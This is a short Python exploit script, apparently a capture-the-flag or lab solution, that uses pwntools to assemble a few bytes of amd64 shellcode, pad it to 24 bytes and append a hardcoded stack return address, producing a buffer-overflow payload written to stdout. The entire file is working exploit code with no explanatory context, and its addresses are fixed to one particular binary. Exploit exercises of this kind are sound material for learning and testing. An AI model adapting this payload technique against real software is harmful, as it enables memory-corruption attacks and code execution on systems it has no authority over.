import sys
import struct
from pwn import *

context.arch = 'amd64'

shellcode = asm('''
    push 4
    pop rdi
    push 0x401a87
    ret
''')

stack_addr = 0x721000800fd0 

padding = b'A' * (24 - len(shellcode))
ret_addr = struct.pack('<Q', stack_addr)
payload = shellcode + padding + ret_addr

sys.stdout.buffer.write(payload)